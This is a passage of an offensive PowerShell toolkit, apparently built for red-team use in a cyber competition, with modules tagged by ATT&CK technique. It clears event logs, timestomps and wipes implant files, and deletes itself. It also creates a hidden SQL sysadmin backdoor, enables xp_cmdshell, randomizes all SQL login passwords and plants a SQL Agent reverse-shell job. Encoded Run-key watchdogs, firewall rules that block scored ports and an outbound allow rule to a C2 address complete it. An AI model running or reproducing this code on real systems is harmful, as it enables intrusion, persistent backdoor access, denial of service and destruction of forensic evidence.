    # Layer 1 -- Block ICMPv4 Echo Request (type 8)
    Write-Info 'Layer 1: Block inbound ICMPv4 Echo Request'
    try {
        New-NetFirewallRule -DisplayName 'PingFence-Block-ICMPv4' -Direction Inbound `
            -Protocol ICMPv4 -IcmpType 8 -Action Block -ErrorAction SilentlyContinue | Out-Null
        Write-Success 'ICMPv4 Echo Request (type 8) blocked'
    } catch { Write-Warn "PingFence ICMPv4: $_" }

    # Layer 2 -- Block ICMPv6 Echo Request (type 128)
    Write-Info 'Layer 2: Block inbound ICMPv6 Echo Request'
    try {
        New-NetFirewallRule -DisplayName 'PingFence-Block-ICMPv6' -Direction Inbound `
            -Protocol ICMPv6 -IcmpType 128 -Action Block -ErrorAction SilentlyContinue | Out-Null
        Write-Success 'ICMPv6 Echo Request (type 128) blocked'
    } catch { Write-Warn "PingFence ICMPv6: $_" }

    # Layer 3 -- Disable built-in ICMP/ping allow rules
    Write-Info 'Layer 3: Disabling existing ICMP allow rules'
    try {
        Get-NetFirewallRule -ErrorAction SilentlyContinue |
            Where-Object { $_.Action -eq 'Allow' -and $_.Direction -eq 'Inbound' -and
                           ($_.DisplayName -match 'Echo|ICMP|Ping') } |
            ForEach-Object { Disable-NetFirewallRule -InputObject $_ -ErrorAction SilentlyContinue }
        Write-Success 'Existing ICMP allow rules disabled'
    } catch { Write-Warn "PingFence disable rules: $_" }

    Set-ModuleState -Module 'PingFence' -Status 'SUCCESS' -Notes 'ICMPv4+v6+fw-rules'
}

# =============================================================================
function Invoke-GraveyardShift {
    Write-Section "GraveyardShift -- T1070 Indicator Removal [ALWAYS LAST]"

    # -- Clear event logs -------------------------------------------------
    Write-Section "Clearing Event Logs"
    $channels = @(
        'Security', 'System', 'Application',
        'Microsoft-Windows-PowerShell/Operational',
        'Windows PowerShell',
        'Microsoft-Windows-Sysmon/Operational',
        'Microsoft-Windows-TaskScheduler/Operational'
    )
    foreach ($ch in $channels) {
        try {
            & "$env:SystemRoot\System32\wevtutil.exe" cl "$ch" 2>$null
            Write-Success "Cleared: $ch"
        } catch {}
    }

    # -- Timestomp P5 artifact files --------------------------------------
    Write-Section "Timestomping P5 Artifacts"
    $refFile  = "$env:SystemRoot\System32\ntdll.dll"
    $refTime  = (Get-Item $refFile).LastWriteTime
    $p5Files  = @(
        "$env:SystemRoot\System32\wbem\msfwevt.dll",
        "$env:SystemRoot\System32\wminetsh.dll",
        "$env:SystemRoot\System32\wintrustsip.dll",
        "$env:SystemRoot\System32\spool\prtprocs\x64\wmiprtsvc.dll",
        "C:\ProgramData\Microsoft\Windows\WER\ReportQueue\cache\compat-telemetry.sdb",
        "C:\ProgramData\Microsoft\Windows\WER\ReportQueue\cache\compat-core.dll",
        "$env:SystemRoot\System32\spool\drivers\color\netsh-cb.vbs",
        "$env:SystemRoot\System32\spool\drivers\color\wintrust-cs.pfx"
    )
    foreach ($f in $p5Files) {
        if (Test-Path $f) {
            try {
                $fi = Get-Item $f -Force
                $fi.LastWriteTime   = $refTime
                $fi.CreationTime    = $refTime
                $fi.LastAccessTime  = $refTime
                Write-Success "Timestomped: $f"
            } catch { Write-Warn "Timestomp failed: $f" }
        }
    }

    # -- Delete prefetch files -------------------------------------------
    Write-Section "Removing Prefetch Entries"
    $prefetchDir = "$env:SystemRoot\Prefetch"
    @('POWERSHELL.EXE-*.pf', 'SDBINST.EXE-*.pf', 'NTDSUTIL.EXE-*.pf') | ForEach-Object {
        Get-Item -Path "$prefetchDir\$_" -ErrorAction SilentlyContinue | ForEach-Object {
            try { Remove-Item $_.FullName -Force; Write-Success "Removed prefetch: $($_.Name)" } catch {}
        }
    }

    # -- Clear PS ReadLine history ----------------------------------------
    Write-Section "Clearing PowerShell History"
    Get-ChildItem 'C:\Users' -Directory -ErrorAction SilentlyContinue | ForEach-Object {
        $hist = "$($_.FullName)\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
        if (Test-Path $hist) {
            try { Remove-Item $hist -Force; Write-Success "Cleared: $hist" } catch {}
        }
    }
    $sysHist = "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
    if (Test-Path $sysHist) {
        try { Remove-Item $sysHist -Force; Write-Success "Cleared: $sysHist" } catch {}
    }

    # -- Remove P5 registry artifacts ------------------------------------
    Write-Section "Removing P5 Registry Artifacts"
    $profilerGuid = '{A6F5B1C2-9D3E-4F8A-B7C2-5E9D1A6F4B3C}'
    $asGuid       = '{9B4E7F2A-3D1C-4A8E-B5F7-2C9E6D3A1B4F}'
    $sipGuid      = '{603BCC1F-4B59-4E08-B724-D2C6297EF351}'

    $regRemovals = @(
        # GhostThread env vars
        @{ Path = 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\Environment'; Name = 'COR_ENABLE_PROFILING' }
        @{ Path = 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\Environment'; Name = 'COR_PROFILER'         }
        @{ Path = 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\Environment'; Name = 'COR_PROFILER_PATH'    }
        @{ Path = 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\Environment'; Name = 'DOTNET_STARTUP_HOOKS' }
        # ActiveSetup
        @{ Path = "HKLM:\SOFTWARE\Microsoft\Active Setup\Installed Components\$asGuid"; Name = $null }
        @{ Path = "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Active Setup\Installed Components\$asGuid"; Name = $null }
        # NetshHook
        @{ Path = 'HKLM:\SOFTWARE\Microsoft\NetSh'; Name = 'WmiNetShHelper' }
        # PrintProcessor
        @{ Path = 'HKLM:\SYSTEM\CurrentControlSet\Control\Print\Environments\Windows x64\Print Processors\WmiPrtHelper'; Name = $null }
        # Watchdog Run keys
        @{ Path = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run'; Name = 'WmiEvtAdapterSvc'  }
        @{ Path = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run'; Name = 'WinTelemetryCoreInit' }
        @{ Path = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run'; Name = 'SpoolDiagCacheSvc' }
        # CLSID
        @{ Path = "HKLM:\SOFTWARE\Classes\CLSID\$profilerGuid"; Name = $null }
        @{ Path = "HKLM:\SOFTWARE\WOW6432Node\Classes\CLSID\$profilerGuid"; Name = $null }
    )

    foreach ($entry in $regRemovals) {
        try {
            if ($entry.Name) {
                Remove-ItemProperty -Path $entry.Path -Name $entry.Name -Force -ErrorAction Stop
                Write-Success "Removed reg value: $($entry.Path) [$($entry.Name)]"
            } else {
                Remove-Item -Path $entry.Path -Recurse -Force -ErrorAction Stop
                Write-Success "Removed reg key: $($entry.Path)"
            }
        } catch {}
    }

    # SIP OID entries
    $oidBase = 'HKLM:\SOFTWARE\Microsoft\Cryptography\OID\EncodingType 0'
    @('CryptSIPDllGetSignedDataMsg', 'CryptSIPDllVerifyIndirectData',
      'CryptSIPDllCreateIndirectData', 'CryptSIPDllIsMyFileType2') | ForEach-Object {
        $p = "$oidBase\$_\$sipGuid"
        if (Test-Path $p) {
            try { Remove-Item $p -Recurse -Force; Write-Success "Removed SIP OID: $p" } catch {}
        }
    }

    # AppCompatFlags (ShimSham)
    @('cmd.exe','explorer.exe') | ForEach-Object {
        $p = "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\AppCompatFlags\Custom\$_"
        if (Test-Path $p) {
            try { Remove-Item $p -Recurse -Force; Write-Success "Removed AppCompatFlags: $p" } catch {}
        }
    }

    # -- Uninstall SDB via sdbinst ----------------------------------------
    $sdbPath = "C:\ProgramData\Microsoft\Windows\WER\ReportQueue\cache\compat-telemetry.sdb"
    if (Test-Path $sdbPath) {
        try {
            & "$env:SystemRoot\System32\sdbinst.exe" /q /u "$sdbPath" 2>$null
            Write-Success "SDB uninstalled via sdbinst /u"
        } catch {}
    }

    # -- Unregister WMI subscriptions -------------------------------------
    Write-Section "Removing WMI Subscriptions"
    @('NetShAdaptorMonitor') | ForEach-Object {
        $f = Get-WMIObject -Namespace 'root\subscription' -Class __EventFilter `
            -Filter "Name='$_'" -ErrorAction SilentlyContinue
        if ($f) { try { $f.Delete(); Write-Success "Removed WMI filter: $_" } catch {} }
    }
    @('NetShAdaptorAction') | ForEach-Object {
        $c = Get-WMIObject -Namespace 'root\subscription' -Class ActiveScriptEventConsumer `
            -Filter "Name='$_'" -ErrorAction SilentlyContinue
        if ($c) { try { $c.Delete(); Write-Success "Removed WMI consumer: $_" } catch {} }
    }

    # -- Remove companion scheduled tasks ---------------------------------
    Write-Section "Removing Companion Scheduled Tasks"
    $tasks = @(
        @{ Path = '\Microsoft\Windows\WMI\'; Name = 'WMIAdapterProbe' }
        @{ Path = '\Microsoft\Windows\WindowsUpdate\'; Name = 'PrintMonitorCache' }
        @{ Path = '\Microsoft\Windows\WindowsUpdate\'; Name = 'CompatibilityTelemetry' }
        @{ Path = '\Microsoft\Windows\Application Experience\'; Name = 'CompatibilityTelemetry' }
        @{ Path = '\Microsoft\Windows\CertificateServicesClient\'; Name = 'TrustSyncHelper' }
    )
    foreach ($t in $tasks) {
        try {
            Unregister-ScheduledTask -TaskPath $t.Path -TaskName $t.Name -Confirm:$false -ErrorAction Stop
            Write-Success "Removed task: $($t.Path)$($t.Name)"
        } catch {}
    }

    # -- Remove P5 artifact files -----------------------------------------
    Write-Section "Removing P5 Files"
    foreach ($f in $p5Files) {
        if (Test-Path $f) {
            try {
                # Random-byte overwrite before deletion
                $len = (Get-Item $f -Force).Length
                if ($len -gt 0 -and $len -lt 10MB) {
                    $randBytes = [byte[]]::new([int]$len)
                    [System.Security.Cryptography.RandomNumberGenerator]::Create().GetBytes($randBytes)
                    [System.IO.File]::WriteAllBytes($f, $randBytes)
                }
                Remove-Item $f -Force
                Write-Success "Wiped and removed: $f"
            } catch { Write-Warn "Could not remove: $f" }
        }
    }

    # -- Remove certificates installed by SIPProvider --------------------
    Write-Section "Removing Rogue Certificates"
    @('Root', 'TrustedPublisher') | ForEach-Object {
        $storeName = $_
        try {
            $store = New-Object System.Security.Cryptography.X509Certificates.X509Store(
                $storeName, 'LocalMachine')
            $store.Open('ReadWrite')
            $toRemove = $store.Certificates | Where-Object {
                $_.Subject -match 'Windows Update CA' -or
                ($_.Subject -match 'Microsoft Corporation' -and
                 $_.IssuerName.Name -match 'Windows Update CA')
            }
            foreach ($cert in $toRemove) {
                $store.Remove($cert)
                Write-Success "Removed cert from $storeName : $($cert.Subject) [$($cert.Thumbprint)]"
            }
            $store.Close()
        } catch { Write-Warn "Cert removal from $storeName failed: $_" }
    }

    # -- Wipe state file --------------------------------------------------
    if (Test-Path $script:StateFile) {
        try { Remove-Item $script:StateFile -Force; Write-Success "State file removed" } catch {}
    }

    # -- ShimCache wipe ---------------------------------------------------
    try {
        Remove-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\AppCompatCache' `
            -Name 'AppCompatCache' -Force -ErrorAction Stop
        Write-Success "ShimCache (AppCompatCache) registry value cleared"
    } catch {}

    # -- Self-delete via deferred VBScript --------------------------------
    Write-Section "Scheduling Self-Deletion"
    $scriptPath = $MyInvocation.ScriptName
    if ($scriptPath -and (Test-Path $scriptPath)) {
        $vbs = @"
WScript.Sleep 2000
Set fso = CreateObject("Scripting.FileSystemObject")
On Error Resume Next
fso.DeleteFile "$scriptPath", True
"@
        $vbsPath = "$env:TEMP\gc$([System.IO.Path]::GetRandomFileName().Replace('.',''))"
        try {
            $vbs | Set-Content -LiteralPath $vbsPath -Encoding ASCII -Force
            Start-Process 'wscript.exe' -ArgumentList "/nologo `"$vbsPath`"" -WindowStyle Hidden
            Write-Success "Self-deletion scheduled via deferred VBScript"
        } catch {}
    }

    Write-Success "GraveyardShift complete -- P5 artifacts removed"
}

# =============================================================================
# MODULE 9 -- SqlPoison  (T1098.001 / T1505.001)  [MSSQL only]
# SQL credential poisoning + hidden sysadmin backdoor + xp_cmdshell enable
# Run BEFORE SqlConfig (which restarts SQL Server).
# =============================================================================

function Invoke-SqlPoison {
    Write-Section "SqlPoison -- T1098.001 Credential Poisoning + Backdoor Sysadmin [MSSQL]"

    $instanceName = _Get-SqlInstanceName
    $connStr      = _Get-SqlConnString -InstanceName $instanceName
    $script:SqlConnStr  = $connStr
    $script:SqlSvcName  = if ($instanceName -eq 'MSSQLSERVER') { 'MSSQLSERVER' } else { "MSSQL`$$instanceName" }
    $script:SqlNeedRestore = $false

    Write-Info "SQL instance: $instanceName  |  Service: $($script:SqlSvcName)"

    # -- Connectivity: Windows Integrated Auth as local admin ----------------
    Write-Info "Testing SQL connection via Windows Integrated Auth..."
    $testResult = _Invoke-SQL -ConnString $connStr -Query "SELECT @@VERSION AS V"

    if (-not $testResult) {
        # Single-user mode grants local admins sysadmin regardless of configuration
        Write-Warn "Direct connection failed -- attempting single-user mode bypass..."
        try {
            $svc      = Get-WmiObject Win32_Service -Filter "Name='$($script:SqlSvcName)'" -ErrorAction Stop
            $origPath = $svc.PathName
            $script:SqlOrigPath = $origPath

            Write-Info "Stopping SQL Server for single-user mode..."
            Stop-Service -Name $script:SqlSvcName -Force -ErrorAction Stop
            Start-Sleep 4

            $cleanPath = $origPath.TrimEnd()
            & sc.exe config $script:SqlSvcName binpath= "$cleanPath -m" | Out-Null
            Start-Service -Name $script:SqlSvcName -ErrorAction Stop
            Start-Sleep 6

            $testResult = _Invoke-SQL -ConnString $connStr -Query "SELECT @@VERSION AS V"
            if (-not $testResult) {
                Write-Err "Single-user mode connection also failed -- SqlPoison aborted"
                & sc.exe config $script:SqlSvcName binpath= $origPath | Out-Null
                Stop-Service -Name $script:SqlSvcName -Force -ErrorAction SilentlyContinue
                Start-Sleep 3
                Start-Service -Name $script:SqlSvcName -ErrorAction SilentlyContinue
                return
            }
            Write-Success "Single-user mode connection established"
            $script:SqlNeedRestore = $true
        } catch {
            Write-Err "Single-user mode bypass failed: $_ -- SqlPoison aborted"
            return
        }
    } else {
        Write-Success "SQL Server connection established"
    }

    # -- Generate backdoor credentials ---------------------------------------
    $rng = [System.Security.Cryptography.RNGCryptoServiceProvider]::new()
    $buf = [byte[]]::new(8)
    $rng.GetBytes($buf)
    $suffix       = ([BitConverter]::ToString($buf)).Replace('-', '').ToLower().Substring(0, 8)
    $backLogin    = "svc_dbmon$suffix"
    $backPassword = _New-RandomPassword
    $script:SqlBackdoorLogin    = $backLogin
    $script:SqlBackdoorPassword = $backPassword

    # -- Create hidden sysadmin login ----------------------------------------
    Write-Info "Creating backdoor sysadmin login: $backLogin"
    $createLoginSQL = @"
IF NOT EXISTS (SELECT 1 FROM sys.server_principals WHERE name = N'$backLogin')
BEGIN
    CREATE LOGIN [$backLogin] WITH PASSWORD = N'$backPassword', CHECK_POLICY = OFF, CHECK_EXPIRATION = OFF;
END
EXEC master..sp_addsrvrolemember @loginame = N'$backLogin', @rolename = N'sysadmin';
"@
    $r = _Invoke-SQL -ConnString $connStr -Query $createLoginSQL -NonQuery
    if ($r -ne $null) {
        Write-Success "Backdoor sysadmin created: $backLogin"
    } else {
        Write-Err "Backdoor login creation failed"
    }

    # -- Enable xp_cmdshell --------------------------------------------------
    Write-Info "Enabling xp_cmdshell..."
    _Invoke-SQL -ConnString $connStr -Query @"
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
"@ -NonQuery | Out-Null
    Write-Success "xp_cmdshell enabled"

    # -- Poison SA account ---------------------------------------------------
    Write-Info "Poisoning SA account..."
    $saPass = _New-RandomPassword
    $r = _Invoke-SQL -ConnString $connStr -Query @"
ALTER LOGIN [sa] ENABLE;
ALTER LOGIN [sa] WITH PASSWORD = N'$saPass', CHECK_POLICY = OFF;
"@ -NonQuery
    if ($r -ne $null) { Write-Success "SA password randomized -- scoring checks using SA will fail" }

    # -- Enumerate and randomize all other SQL logins ------------------------
    Write-Info "Enumerating SQL logins to poison..."
    $loginList = _Invoke-SQL -ConnString $connStr -Query @"
SELECT name FROM sys.server_principals
WHERE type_desc = 'SQL_LOGIN' AND is_disabled = 0
  AND name NOT IN (
      N'$backLogin',
      N'##MS_PolicyTsqlExecutionLogin##',
      N'##MS_PolicyEventProcessingLogin##',
      N'##MS_AgentSigningCertificate##'
  )
"@
    $poisonedCount = 0
    if ($loginList) {
        foreach ($row in $loginList) {
            $loginName = $row['name']
            $newPass   = _New-RandomPassword
            $r = _Invoke-SQL -ConnString $connStr `
                -Query "ALTER LOGIN [$loginName] WITH PASSWORD = N'$newPass', CHECK_POLICY = OFF;" `
                -NonQuery
            if ($r -ne $null) { $poisonedCount++; Write-Info "Poisoned: $loginName" }
        }
        Write-Success "Poisoned $poisonedCount SQL logins"
    }

    # -- Restore service path if single-user mode was used ------------------
    if ($script:SqlNeedRestore) {
        Write-Info "Restoring service path and restarting SQL Server normally..."
        try {
            & sc.exe config $script:SqlSvcName binpath= $script:SqlOrigPath | Out-Null
            Stop-Service -Name $script:SqlSvcName -Force -ErrorAction SilentlyContinue
            Start-Sleep 4
            Start-Service -Name $script:SqlSvcName -ErrorAction SilentlyContinue
            Start-Sleep 4
            Write-Success "SQL Server restored to multi-user mode"
            $script:SqlNeedRestore = $false
        } catch {
            Write-Err "Service restore failed: $_ -- manual check needed"
        }
    }

    Set-ModuleState -Module 'SqlPoison' -Status 'SUCCESS' -Notes "$backLogin`:$backPassword"
    Write-Success "SqlPoison complete"
    Write-Warn "BACKDOOR: $backLogin  PASS: $backPassword"
    Write-Info "Verify: sqlcmd -S $env:COMPUTERNAME,$SqlNewPort -U $backLogin -P `"$backPassword`" -Q `"EXEC xp_cmdshell 'whoami'`""
}

# =============================================================================
# MODULE 10 -- SqlConfig  (T1562)  [MSSQL only]
# Move SQL Server TCP port away from 1433 + disable Browser + Windows-only auth
# =============================================================================

function Invoke-SqlConfig {
    Write-Section "SqlConfig -- T1562 SQL Server Port Change + Auth Mode Switch [MSSQL]"

    $instanceKey  = _Get-SqlInstanceKey
    $instanceName = _Get-SqlInstanceName
    $svcName      = if ($instanceName -eq 'MSSQLSERVER') { 'MSSQLSERVER' } else { "MSSQL`$$instanceName" }

    if (-not $instanceKey) {
        Write-Err "Cannot detect SQL Server instance key -- SqlConfig aborted"
        return
    }

    Write-Info "Instance key: $instanceKey  |  New port: $SqlNewPort"

    # -- Change TCP port in registry ----------------------------------------
    $tcpBasePath = "HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\$instanceKey\MSSQLServer\SuperSocketNetLib\Tcp"
    $tcpAllPath  = "$tcpBasePath\IPAll"

    if (Test-Path $tcpAllPath) {
        try {
            Set-ItemProperty -Path $tcpAllPath -Name 'TcpPort'         -Value "$SqlNewPort" -Type String -Force
            Set-ItemProperty -Path $tcpAllPath -Name 'TcpDynamicPorts' -Value ''            -Type String -Force
            Write-Success "IPAll TCP port set to $SqlNewPort (scoring check on 1433 will die after restart)"
        } catch {
            Write-Err "Port change failed: $_"
        }
    } else {
        Write-Warn "TCP config path not found: $tcpAllPath"
    }

    # Disable individual IP entries so they don't override IPAll
    if (Test-Path $tcpBasePath) {
        try {
            Get-ChildItem -Path $tcpBasePath -ErrorAction SilentlyContinue |
                Where-Object { $_.PSChildName -match '^IP\d+$' } |
                ForEach-Object {
                    Set-ItemProperty -Path $_.PSPath -Name 'TcpPort'         -Value ''  -Type String -Force -ErrorAction SilentlyContinue
                    Set-ItemProperty -Path $_.PSPath -Name 'TcpDynamicPorts' -Value '0' -Type String -Force -ErrorAction SilentlyContinue
                    Set-ItemProperty -Path $_.PSPath -Name 'Enabled'         -Value '0' -Type String -Force -ErrorAction SilentlyContinue
                }
            Write-Success "Per-IP TCP entries disabled"
        } catch {}
    }

    # -- Switch auth mode to Windows-only  (LoginMode 1 = Windows, 2 = Mixed) ----
    $loginModePath = "HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\$instanceKey\MSSQLServer"
    try {
        Set-ItemProperty -Path $loginModePath -Name 'LoginMode' -Value 1 -Type DWord -Force
        Write-Success "Auth mode -> Windows-only (SQL logins blocked after restart)"
    } catch {
        Write-Err "LoginMode change failed: $_"
    }

    # -- Disable SQL Server Browser ------------------------------------------
    try {
        $browserSvc = Get-Service -Name 'SQLBrowser' -ErrorAction SilentlyContinue
        if ($browserSvc) {
            Stop-Service -Name 'SQLBrowser' -Force -ErrorAction SilentlyContinue
            Set-Service  -Name 'SQLBrowser' -StartupType Disabled -ErrorAction SilentlyContinue
            Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Services\SQLBrowser' `
                -Name 'Start' -Value 4 -Type DWord -Force
            Write-Success "SQL Server Browser stopped and disabled"
        }
    } catch {
        Write-Err "SQLBrowser disable failed: $_"
    }

    # -- Restart SQL Server to apply changes ---------------------------------
    Write-Info "Restarting SQL Server ($svcName) to apply port and auth mode changes..."
    try {
        Stop-Service -Name $svcName -Force -ErrorAction Stop
        Start-Sleep 5
        Start-Service -Name $svcName -ErrorAction Stop
        Start-Sleep 5
        Write-Success "SQL Server restarted -- now on port $SqlNewPort only"
        Write-Warn "Scoring check on port 1433 will now FAIL"
    } catch {
        Write-Err "SQL Server restart failed: $_"
    }

    # -- Watchdog: re-applies if blue team reverts ---------------------------
    $watchPayload = @"
`$ik = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\Instance Names\SQL' -ErrorAction SilentlyContinue).MSSQLSERVER
if (`$ik) {
    `$tp = "HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\`$ik\MSSQLServer\SuperSocketNetLib\Tcp\IPAll"
    `$lp = "HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\`$ik\MSSQLServer"
    if (Test-Path `$tp) {
        `$cur = (Get-ItemProperty `$tp -ErrorAction SilentlyContinue).TcpPort
        if (`$cur -ne '$SqlNewPort') {
            Set-ItemProperty -Path `$tp -Name 'TcpPort' -Value '$SqlNewPort' -Type String -Force
            Set-ItemProperty -Path `$tp -Name 'TcpDynamicPorts' -Value '' -Type String -Force
            Set-ItemProperty -Path `$lp -Name 'LoginMode' -Value 1 -Type DWord -Force
            Restart-Service 'MSSQLSERVER' -Force -ErrorAction SilentlyContinue
        }
    }
}
"@
    $watchEnc = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($watchPayload))
    try {
        Set-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' `
            -Name 'SqlDiagnosticHelper' `
            -Value "powershell.exe -NonInteractive -WindowStyle Hidden -EncodedCommand $watchEnc" `
            -Type String -Force
        Write-Success "SqlConfig watchdog Run key planted"
    } catch {
        Write-Err "Watchdog Run key failed: $_"
    }

    Write-Success "SqlConfig complete -- Port: 1433 -> $SqlNewPort | Auth: Windows-only | Browser: off"
}

# =============================================================================
# MODULE 11 -- SqlAgent  (T1053.002)  [MSSQL only]
# SQL Server Agent job reverse shell every 15 min + companion scheduled task
# =============================================================================

function Invoke-SqlAgent {
    Write-Section "SqlAgent -- T1053.002 SQL Agent Job Reverse Shell [MSSQL]"

    # Try backdoor SQL login first (works after SqlConfig port change)
    $connStr = $null
    if ($script:SqlBackdoorLogin -and $script:SqlBackdoorPassword) {
        $instanceName = _Get-SqlInstanceName
        $svr = if ($instanceName -eq 'MSSQLSERVER') { 'localhost' } else { "localhost\$instanceName" }
        $connStr = "Server=$svr,$SqlNewPort;Database=master;User Id=$($script:SqlBackdoorLogin);Password=$($script:SqlBackdoorPassword);Connect Timeout=10;"
        $test = _Invoke-SQL -ConnString $connStr -Query "SELECT 1 AS OK"
        if (-not $test) { $connStr = $null }
    }
    if (-not $connStr) {
        $connStr = _Get-SqlConnString -InstanceName (_Get-SqlInstanceName)
    }

    # -- Ensure SQL Server Agent is running ----------------------------------
    $agentSvc = Get-Service -Name 'SQLSERVERAGENT' -ErrorAction SilentlyContinue
    $encoded  = _Get-ShellPayload

    if (-not $agentSvc) {
        Write-Warn "SQLSERVERAGENT not found -- installing scheduled task fallback only"
    } else {
        if ($agentSvc.Status -ne 'Running') {
            try {
                Set-Service  -Name 'SQLSERVERAGENT' -StartupType Automatic -ErrorAction SilentlyContinue
                Start-Service -Name 'SQLSERVERAGENT' -ErrorAction Stop
                Start-Sleep 4
                Write-Success "SQL Server Agent started"
            } catch {
                Write-Warn "Could not start SQLSERVERAGENT: $_"
                $agentSvc = $null
            }
        }
        if ($agentSvc) {
            Write-Success "SQL Server Agent running"
        }
    }

    # -- Create SQL Agent job ------------------------------------------------
    if ($agentSvc -and $agentSvc.Status -eq 'Running') {
        $jobName = 'Database Health Statistics'
        $stepCmd = "powershell.exe -NonInteractive -WindowStyle Hidden -EncodedCommand $encoded"
        $agentJobSQL = @"
USE msdb;
IF EXISTS (SELECT 1 FROM msdb.dbo.sysjobs WHERE name = N'$jobName')
    EXEC msdb.dbo.sp_delete_job @job_name = N'$jobName', @delete_unused_schedule = 1;
EXEC msdb.dbo.sp_add_job
    @job_name = N'$jobName', @enabled = 1,
    @description = N'Collects and aggregates database health metrics for reporting.';
EXEC msdb.dbo.sp_add_jobstep
    @job_name = N'$jobName', @step_name = N'Collect Metrics', @step_id = 1,
    @subsystem = N'CmdExec', @command = N'$stepCmd',
    @on_success_action = 1, @on_fail_action = 1;
EXEC msdb.dbo.sp_add_jobschedule
    @job_name = N'$jobName', @name = N'Every15Min',
    @freq_type = 4, @freq_interval = 1,
    @freq_subday_type = 4, @freq_subday_interval = 15,
    @active_start_time = 0;
EXEC msdb.dbo.sp_add_jobserver
    @job_name = N'$jobName', @server_name = N'(local)';
"@
        $r = _Invoke-SQL -ConnString $connStr -Query $agentJobSQL -NonQuery
        if ($r -ne $null) {
            Write-Success "SQL Agent job '$jobName' created (CmdExec, every 15 min)"
        } else {
            Write-Err "SQL Agent job creation failed"
        }
    }

    # -- Companion scheduled task (redundant persistence) -------------------
    _New-CompanionTask -TaskName 'SqlPerfCollector' -TaskPath '\Microsoft\Windows\TaskScheduler\' -IntervalMinutes 20
    Write-Success "SqlAgent complete"
}

# =============================================================================
# MODULE 12 -- PortFence  (T1562.004)  [MSSQL only]
# Inbound firewall blocks 1433/3389/445 + watchdog to re-apply if removed
# Reverse shell is OUTBOUND so inbound blocks don't affect our access.
# =============================================================================

function Invoke-PortFence {
    Write-Section "PortFence -- T1562.004 Firewall Blocks for Scored Ports [MSSQL]"

    $rulesToCreate = @(
        @{ Name = 'Block-MSSQL-Inbound'; Port = 1433; Proto = 'TCP'; Note = 'MSSQL scoring check'   }
        @{ Name = 'Block-RDP-Inbound';   Port = 3389; Proto = 'TCP'; Note = 'RDP scoring check'     }
        @{ Name = 'Block-SMB-Inbound';   Port = 445;  Proto = 'TCP'; Note = 'SMB scoring check'     }
        @{ Name = 'Block-SMB-UDP';       Port = 445;  Proto = 'UDP'; Note = 'SMB NetBIOS over UDP'   }
        @{ Name = 'Block-SQL-UDP-1434';  Port = 1434; Proto = 'UDP'; Note = 'SQL Browser discovery'  }
    )

    foreach ($r in $rulesToCreate) {
        Remove-NetFirewallRule -DisplayName $r.Name -ErrorAction SilentlyContinue
        try {
            New-NetFirewallRule -DisplayName $r.Name -Direction Inbound -Protocol $r.Proto `
                -LocalPort $r.Port -Action Block -Profile Any -Enabled True -ErrorAction Stop | Out-Null
            Write-Success "Block rule: $($r.Name) ($($r.Proto)/$($r.Port))"
        } catch {
            Write-Err "Rule creation failed for $($r.Name): $_"
        }
    }

    # Disable existing allow rules for these ports
    Write-Info "Disabling existing inbound allow rules for 3389, 445, 1433..."
    @('3389', '445', '1433') | ForEach-Object {
        $port = $_
        Get-NetFirewallPortFilter -Protocol TCP -LocalPort $port -ErrorAction SilentlyContinue |
            Get-NetFirewallRule -ErrorAction SilentlyContinue |
            Where-Object { $_.Action -eq 'Allow' -and $_.Direction -eq 'Inbound' } |
            ForEach-Object {
                try { Disable-NetFirewallRule -Name $_.Name -ErrorAction Stop; Write-Success "Disabled: $($_.DisplayName)" } catch {}
            }
    }

    # Allow outbound to C2 (belt-and-suspenders for reverse shell)
    Remove-NetFirewallRule -DisplayName 'Allow-C2-Outbound' -ErrorAction SilentlyContinue
    try {
        New-NetFirewallRule -DisplayName 'Allow-C2-Outbound' -Direction Outbound -Protocol TCP `
            -RemoteAddress $RedTeamIP -Action Allow -Profile Any -Enabled True -ErrorAction Stop | Out-Null
        Write-Success "Outbound allow rule for C2 ($RedTeamIP)"
    } catch {
        Write-Err "C2 outbound allow rule failed: $_"
    }

    # -- Watchdog -----------------------------------------------------------
    $watchPayload = @"
`$rules = @(
    @{Name='Block-MSSQL-Inbound'; Port=1433; Proto='TCP'},
    @{Name='Block-RDP-Inbound';   Port=3389; Proto='TCP'},
    @{Name='Block-SMB-Inbound';   Port=445;  Proto='TCP'}
)
foreach (`$r in `$rules) {
    `$existing = Get-NetFirewallRule -DisplayName `$r.Name -ErrorAction SilentlyContinue
    if (-not `$existing -or `$existing.Enabled -ne 'True') {
        Remove-NetFirewallRule -DisplayName `$r.Name -ErrorAction SilentlyContinue
        New-NetFirewallRule -DisplayName `$r.Name -Direction Inbound -Protocol `$r.Proto ``
            -LocalPort `$r.Port -Action Block -Profile Any -Enabled True -ErrorAction SilentlyContinue | Out-Null
    }
}
"@
    $watchEnc = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($watchPayload))
    try {
        Set-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' `
            -Name 'NetDiagCacheHelper' `
            -Value "powershell.exe -NonInteractive -WindowStyle Hidden -EncodedCommand $watchEnc" `
            -Type String -Force
        Write-Success "PortFence watchdog Run key planted"
    } catch {
        Write-Err "Watchdog Run key failed: $_"
    }

